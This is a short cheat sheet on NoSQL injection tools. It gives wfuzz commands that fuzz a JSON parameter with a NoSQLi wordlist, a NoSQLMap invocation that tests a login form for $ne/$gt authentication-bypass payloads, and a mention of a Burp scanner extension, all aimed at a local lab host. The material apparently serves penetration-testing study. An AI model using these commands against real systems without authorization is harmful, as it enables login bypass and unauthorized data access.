# NoSQLi Tools

## Fuzzing (wfuzz)

Fuzz a parameter with a NoSQLi wordlist and watch for a response whose size differs from the rest:

```sh
wfuzz -z file,/usr/share/seclists/Fuzzing/Databases/NoSQL.txt \
  -u http://127.0.0.1/index.php -d '{"trackingNum": FUZZ}'
```

A payload whose response length stands out (for example 136 chars against 35 for everything else) is the one to resend by hand. Wordlists: `seclists/Fuzzing/Databases/NoSQL.txt`, `nosqlinjection_wordlists/mongodb_nosqli.txt`.

---

## NoSQLMap

Python 2 tool for finding NoSQLi (the Docker image tends not to work):

```sh
git clone https://github.com/codingo/NoSQLMap.git
python2 nosqlmap.py --attack 2 --victim 127.0.0.1 --webPort 80 --uri /index.php \
  --httpMethod POST \
  --postData email,admin@mangomail.com,password,qwerty \
  --injectedParameter 1 --injectSize 4
```

`--attack 2` is a web attack, `--injectedParameter 1` tests the password field. It reports which `$ne` / `$gt` / `$where` payloads worked (the `$ne` / `$gt` hits are the auth bypass).

---

## Burp

Burp-NoSQLiScanner extension (needs Burp Suite Professional).
